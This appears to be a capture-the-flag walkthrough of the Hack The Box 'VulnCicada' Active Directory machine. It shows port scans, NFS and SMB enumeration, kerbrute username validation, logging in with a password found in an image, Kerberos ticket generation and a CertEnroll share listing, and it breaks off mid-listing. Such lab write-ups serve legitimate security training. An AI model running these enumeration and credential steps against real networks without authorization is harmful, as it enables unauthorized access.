---
title: 'HTB VulnCicada: Windows AD Machine Writeup'
description: 'HTB VulnCicada writeup: enumeration, AD attacks, privilege escalation and root.'
date: 2025-11-06
last_modified_at: 2025-11-06
categories:
- Walkthroughs
tags:
- htb
- walkthrough
- windows
- active-directory
- certipy-ad
- smb
- kerberos
- medium
author: Nab6eel
layout: post
image: /assets/img/posts/vulncicada/cover.png
target_type: Machine
os: Windows
difficulty: Medium
---

Medium/Windows

# Rustscan

```
rustscan -a "$IP" -- -sCV -T4 -A
```

```
Open 10.129.234.48:53
Open 10.129.234.48:80
Open 10.129.234.48:88
Open 10.129.234.48:111
Open 10.129.234.48:135
Open 10.129.234.48:139
Open 10.129.234.48:389
Open 10.129.234.48:445
Open 10.129.234.48:464
Open 10.129.234.48:593
Open 10.129.234.48:636
Open 10.129.234.48:2049
Open 10.129.234.48:3268
Open 10.129.234.48:3269
Open 10.129.234.48:3389
Open 10.129.234.48:9389
Open 10.129.234.48:49664
Open 10.129.234.48:49668
Open 10.129.234.48:55709
Open 10.129.234.48:55710
Open 10.129.234.48:55730
Open 10.129.234.48:55795
Open 10.129.234.48:59105
Open 10.129.234.48:59341
```

# Nmap

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-11-06 13:07:52Z)
111/tcp   open  rpcbind       2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2025-11-06T12:00:17
|_Not valid after:  2026-11-06T12:00:17
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2025-11-06T12:00:17
|_Not valid after:  2026-11-06T12:00:17
|_ssl-date: TLS randomness does not represent time
2049/tcp  open  nlockmgr      1-4 (RPC #100021)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2025-11-06T12:00:17
|_Not valid after:  2026-11-06T12:00:17
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-JPQ225.cicada.vl
| Not valid before: 2025-11-06T12:00:17
|_Not valid after:  2026-11-06T12:00:17
|_ssl-date: TLS randomness does not represent time
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2025-11-06T13:09:48+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Not valid before: 2025-11-05T12:07:54
|_Not valid after:  2026-05-07T12:07:54
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
55709/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
55710/tcp open  msrpc         Microsoft Windows RPC
55730/tcp open  msrpc         Microsoft Windows RPC
55795/tcp open  msrpc         Microsoft Windows RPC
59105/tcp open  msrpc         Microsoft Windows RPC
59341/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC-JPQ225; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2025-11-06T13:09:11
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
```

- 2049 NFS

- 3389 RDP

### PORT 80

![VulnCicada(/assets/img/posts/vulncicada/image.png)

# SMB

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ nxc smb "10.129.234.48" -u 'guest' -p ''
SMB         10.129.234.48   445    10.129.234.48    [*]  x64 (name:10.129.234.48) (domain:10.129.234.48) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.234.48   445    10.129.234.48    [-] 10.129.234.48\guest: STATUS_NOT_SUPPORTED
```

- NTML is not supported so switched to Kerbros

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ nxc smb "10.129.234.48" -u 'guest' -p '' -k
SMB         10.129.234.48   445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.234.48   445    DC-JPQ225        [-] cicada.vl\guest: KDC_ERR_CLIENT_REVOKED
```

- Account is disabled

# NFS

```
┌──(kali㉿kali)-[~/htb/vulncicada/nfs/nfs]
└─$ showmount -e 10.129.234.48
Export list for 10.129.234.48:
/profiles (everyone)
```

- profile share available

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ sudo mount 10.129.234.48:/profiles /home/kali/htb/vulncicada/nfs/nfs
```

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ cd nfs/nfs

┌──(kali㉿kali)-[~/htb/vulncicada/nfs/nfs]
└─$ ls
Administrator  Daniel.Marshall  Debra.Wright  Jane.Carter  Jordan.Francis  Joyce.Andrews  Katie.Ward  Megan.Simpson  Richard.Gibbons  Rosie.Powell  Shirley.West
```

- Found usernames and their directorys

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ nxc smb "10.129.234.48" --generate-krb5-file krb5.conf
SMB         10.129.234.48   445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.234.48   445    DC-JPQ225        [+] krb5 conf saved to: krb5.conf
SMB         10.129.234.48   445    DC-JPQ225        [+] Run the following command to use the conf file: export KRB5_CONFIG=krb5.conf
```

### Validate users

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ kerbrute userenum --domain cicada.vl --dc dc-jpq225.cicada.vl users.txt

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 11/06/25 - Ronnie Flathers @ropnop

2025/11/06 08:29:28 >  Using KDC(s):
2025/11/06 08:29:28 >   dc-jpq225.cicada.vl:88

2025/11/06 08:29:29 >  [+] VALID USERNAME:       Debra.Wright@cicada.vl
2025/11/06 08:29:29 >  [+] VALID USERNAME:       Jane.Carter@cicada.vl
2025/11/06 08:29:29 >  [+] VALID USERNAME:       Megan.Simpson@cicada.vl
2025/11/06 08:29:29 >  [+] VALID USERNAME:       Jordan.Francis@cicada.vl
2025/11/06 08:29:29 >  [+] VALID USERNAME:       Daniel.Marshall@cicada.vl
2025/11/06 08:29:29 >  [+] VALID USERNAME:       Administrator@cicada.vl
2025/11/06 08:29:30 >  [+] VALID USERNAME:       Richard.Gibbons@cicada.vl
2025/11/06 08:29:30 >  [+] VALID USERNAME:       Katie.Ward@cicada.vl
2025/11/06 08:29:30 >  [+] VALID USERNAME:       Joyce.Andrews@cicada.vl
2025/11/06 08:29:30 >  [+] VALID USERNAME:       Rosie.Powell@cicada.vl
```

```
┌──(kali㉿kali)-[~/…/vulncicada/nfs/nfs/Rosie.Powell]
└─$ open marketing.png
```

- open image we will see password in stickey note in the image

- By that we got a username : Rosie.Powell and Password : Cicada123

## SMB2

### User Autheticated

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ nxc smb "10.129.64.220" -u Rosie.powell -p Cicada123 -k
SMB         10.129.64.220   445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.64.220   445    DC-JPQ225        [+] cicada.vl\Rosie.powell:Cicada123
```

### Shares

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ nxc smb "10.129.64.220" -u Rosie.powell -p Cicada123 -k --shares
SMB         10.129.64.220   445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.64.220   445    DC-JPQ225        [+] cicada.vl\Rosie.powell:Cicada123
SMB         10.129.64.220   445    DC-JPQ225        [*] Enumerated shares
SMB         10.129.64.220   445    DC-JPQ225        Share           Permissions     Remark
SMB         10.129.64.220   445    DC-JPQ225        -----           -----------     ------
SMB         10.129.64.220   445    DC-JPQ225        ADMIN$                          Remote Admin
SMB         10.129.64.220   445    DC-JPQ225        C$                              Default share
SMB         10.129.64.220   445    DC-JPQ225        CertEnroll      READ            Active Directory Certificate Services share
SMB         10.129.64.220   445    DC-JPQ225        IPC$            READ            Remote IPC
SMB         10.129.64.220   445    DC-JPQ225        NETLOGON        READ            Logon server share
SMB         10.129.64.220   445    DC-JPQ225        profiles$       READ,WRITE
SMB         10.129.64.220   445    DC-JPQ225        SYSVOL          READ            Logon server share
```

- We have access to CertEnroll share. Which is Active Directory Certificate Services share

### Acess the CertEnroll

First Create a TGT ticket using nxc

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ nxc smb "10.129.64.220" -u Rosie.powell -p Cicada123 -k --generate-tgt rosie.powell
SMB         10.129.64.220   445    DC-JPQ225        [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.64.220   445    DC-JPQ225        [+] cicada.vl\Rosie.powell:Cicada123
SMB         10.129.64.220   445    DC-JPQ225        [+] TGT saved to: rosie.powell.ccache
SMB         10.129.64.220   445    DC-JPQ225        [+] Run the following command to use the TGT: export KRB5CCNAME=rosie.powell.ccache

┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ export KRB5CCNAME=rosie.powell.ccache
```

```
┌──(kali㉿kali)-[~/htb/vulncicada]
└─$ impacket-smbclient cicada.vl/rosie.powell@DC-JPQ225.cicada.vl -k -no-pass
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# shares
ADMIN$
C$
CertEnroll
IPC$
NETLOGON
profiles$
SYSVOL
# use CertEnroll
l# ls
drw-rw-rw-          0  Thu Nov  6 09:19:22 2025 .
drw-rw-rw-          0  Fri Sep 13 11:17:59 2024 ..
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(1)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(1).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(10)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(10).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(11)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(11).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(12)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(12).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(13)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(13).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(14)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(14).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(15)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(15).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(16)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(16).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(17)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(17).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(18)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(18).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(19)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(19).crl
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(2)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(2).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(20)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(20).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(21)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(21).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(22)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(22).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(23)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(23).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(24)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(24).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(25)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:04 2025 cicada-DC-JPQ225-CA(25).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:04 2025 cicada-DC-JPQ225-CA(26)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:04 2025 cicada-DC-JPQ225-CA(26).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:04 2025 cicada-DC-JPQ225-CA(27)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:04 2025 cicada-DC-JPQ225-CA(27).crl
-rw-rw-rw-        742  Thu Nov  6 09:14:04 2025 cicada-DC-JPQ225-CA(28)+.crl
-rw-rw-rw-        943  Thu Nov  6 09:14:04 2025 cicada-DC-JPQ225-CA(28).crl
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(3)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(3).crl
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(4)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(4).crl
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(5)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(5).crl
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(6)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(6).crl
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(7)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(7).crl
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(8)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(8).crl
-rw-rw-rw-        741  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(9)+.crl
-rw-rw-rw-        941  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA(9).crl
-rw-rw-rw-        736  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA+.crl
-rw-rw-rw-        933  Thu Nov  6 09:14:05 2025 cicada-DC-JPQ225-CA.crl
-rw-rw-rw-       1385  Sun Sep 15 09:18:43 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(0-1).crt
-rw-rw-rw-        924  Sun Sep 15 03:51:18 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(1).crt
-rw-rw-rw-       1390  Sun Sep 15 09:18:43 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(1-0).crt
-rw-rw-rw-       1390  Sun Sep 15 09:18:43 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(1-2).crt
-rw-rw-rw-        924  Thu Apr 10 04:44:43 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(10).crt
-rw-rw-rw-       1391  Fri Apr 11 01:48:18 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(10-11).crt
-rw-rw-rw-       1391  Thu Apr 10 04:57:00 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(10-9).crt
-rw-rw-rw-        924  Thu Apr 10 04:58:25 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(11).crt
-rw-rw-rw-       1391  Fri Apr 11 01:48:18 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(11-10).crt
-rw-rw-rw-       1391  Fri Apr 11 01:48:18 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(11-12).crt
-rw-rw-rw-        924  Thu Apr 10 05:00:22 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(12).crt
-rw-rw-rw-       1391  Fri Apr 11 01:48:18 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(12-11).crt
-rw-rw-rw-       1391  Fri Apr 11 01:48:18 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(12-13).crt
-rw-rw-rw-        924  Thu Apr 10 05:03:13 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(13).crt
-rw-rw-rw-       1391  Fri Apr 11 01:48:18 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(13-12).crt
-rw-rw-rw-       1391  Tue Jun  3 06:21:47 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(13-14).crt
-rw-rw-rw-        924  Fri Apr 11 01:49:41 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(14).crt
-rw-rw-rw-       1391  Tue Jun  3 06:22:11 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(14-13).crt
-rw-rw-rw-       1391  Tue Jun  3 06:22:11 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(14-15).crt
-rw-rw-rw-        924  Fri Apr 11 01:51:40 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(15).crt
-rw-rw-rw-       1391  Tue Jun  3 06:22:11 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(15-14).crt
-rw-rw-rw-       1391  Tue Jun  3 06:22:12 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(15-16).crt
-rw-rw-rw-        924  Fri Apr 11 01:53:40 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(16).crt
-rw-rw-rw-       1391  Tue Jun  3 06:22:12 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(16-15).crt
-rw-rw-rw-       1391  Wed Jun  4 08:51:26 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(16-17).crt
-rw-rw-rw-        924  Tue Jun  3 06:23:15 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(17).crt
-rw-rw-rw-       1391  Wed Jun  4 08:51:26 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(17-16).crt
-rw-rw-rw-       1391  Wed Jun  4 08:51:26 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(17-18).crt
-rw-rw-rw-        924  Tue Jun  3 06:24:51 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(18).crt
-rw-rw-rw-       1391  Wed Jun  4 08:51:26 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(18-17).crt
-rw-rw-rw-       1391  Wed Jun  4 08:51:27 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(18-19).crt
-rw-rw-rw-        924  Tue Jun  3 06:26:51 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(19).crt
-rw-rw-rw-       1391  Wed Jun  4 08:51:27 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(19-18).crt
-rw-rw-rw-       1391  Wed Jun  4 09:34:59 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(19-20).crt
-rw-rw-rw-        924  Sun Sep 15 03:53:03 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(2).crt
-rw-rw-rw-       1390  Sun Sep 15 09:18:44 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(2-1).crt
-rw-rw-rw-       1390  Sun Sep 29 05:41:29 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(2-3).crt
-rw-rw-rw-        924  Wed Jun  4 08:52:43 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(20).crt
-rw-rw-rw-       1391  Wed Jun  4 09:34:59 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(20-19).crt
-rw-rw-rw-       1391  Wed Jun  4 09:34:59 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(20-21).crt
-rw-rw-rw-        924  Wed Jun  4 08:54:47 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(21).crt
-rw-rw-rw-       1391  Wed Jun  4 09:34:59 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(21-20).crt
-rw-rw-rw-       1391  Wed Jun  4 09:34:59 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(21-22).crt
-rw-rw-rw-        924  Wed Jun  4 08:56:47 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(22).crt
-rw-rw-rw-       1391  Wed Jun  4 09:34:59 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(22-21).crt
-rw-rw-rw-       1391  Wed Jun  4 10:02:35 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(22-23).crt
-rw-rw-rw-        924  Wed Jun  4 09:36:17 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(23).crt
-rw-rw-rw-       1391  Wed Jun  4 10:02:35 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(23-22).crt
-rw-rw-rw-       1391  Wed Jun  4 10:02:35 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(23-24).crt
-rw-rw-rw-        924  Wed Jun  4 09:38:20 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(24).crt
-rw-rw-rw-       1391  Wed Jun  4 10:02:35 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(24-23).crt
-rw-rw-rw-       1391  Wed Jun  4 10:02:35 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(24-25).crt
-rw-rw-rw-        924  Wed Jun  4 09:40:21 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(25).crt
-rw-rw-rw-       1391  Wed Jun  4 10:02:35 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(25-24).crt
-rw-rw-rw-       1391  Thu Nov  6 09:14:04 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(25-26).crt
-rw-rw-rw-        924  Wed Jun  4 10:04:01 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(26).crt
-rw-rw-rw-       1391  Thu Nov  6 09:14:04 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(26-25).crt
-rw-rw-rw-       1391  Thu Nov  6 09:14:04 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(26-27).crt
-rw-rw-rw-        924  Wed Jun  4 10:05:56 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(27).crt
-rw-rw-rw-       1391  Thu Nov  6 09:14:04 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(27-26).crt
-rw-rw-rw-       1391  Thu Nov  6 09:14:04 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(27-28).crt
-rw-rw-rw-        924  Wed Jun  4 10:07:56 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(28).crt
-rw-rw-rw-       1391  Thu Nov  6 09:14:04 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(28-27).crt
-rw-rw-rw-        924  Thu Nov  6 09:15:23 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(29).crt
-rw-rw-rw-        924  Sun Sep 15 09:21:57 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(3).crt
-rw-rw-rw-       1390  Sun Sep 29 05:41:29 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(3-2).crt
-rw-rw-rw-       1390  Sun Sep 29 05:41:29 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(3-4).crt
-rw-rw-rw-        924  Thu Nov  6 09:17:22 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(30).crt
-rw-rw-rw-        924  Thu Nov  6 09:19:22 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(31).crt
-rw-rw-rw-        924  Sun Sep 15 09:24:12 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(4).crt
-rw-rw-rw-       1390  Sun Sep 29 05:41:30 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(4-3).crt
-rw-rw-rw-       1390  Thu Apr 10 04:36:39 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(4-5).crt
-rw-rw-rw-        924  Sun Sep 29 05:43:51 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(5).crt
-rw-rw-rw-       1390  Thu Apr 10 04:36:39 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(5-4).crt
-rw-rw-rw-       1390  Thu Apr 10 04:36:39 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(5-6).crt
-rw-rw-rw-        924  Sun Sep 29 05:44:59 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(6).crt
-rw-rw-rw-       1390  Thu Apr 10 04:36:39 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(6-5).crt
-rw-rw-rw-       1390  Thu Apr 10 04:36:39 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(6-7).crt
-rw-rw-rw-        924  Sun Sep 29 05:46:59 2024 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(7).crt
-rw-rw-rw-       1390  Thu Apr 10 04:36:39 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(7-6).crt
-rw-rw-rw-       1390  Thu Apr 10 04:56:48 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(7-8).crt
-rw-rw-rw-        924  Thu Apr 10 04:40:45 2025 DC-JPQ225.cicada.vl_cicada-DC-JPQ225-CA(8).crt
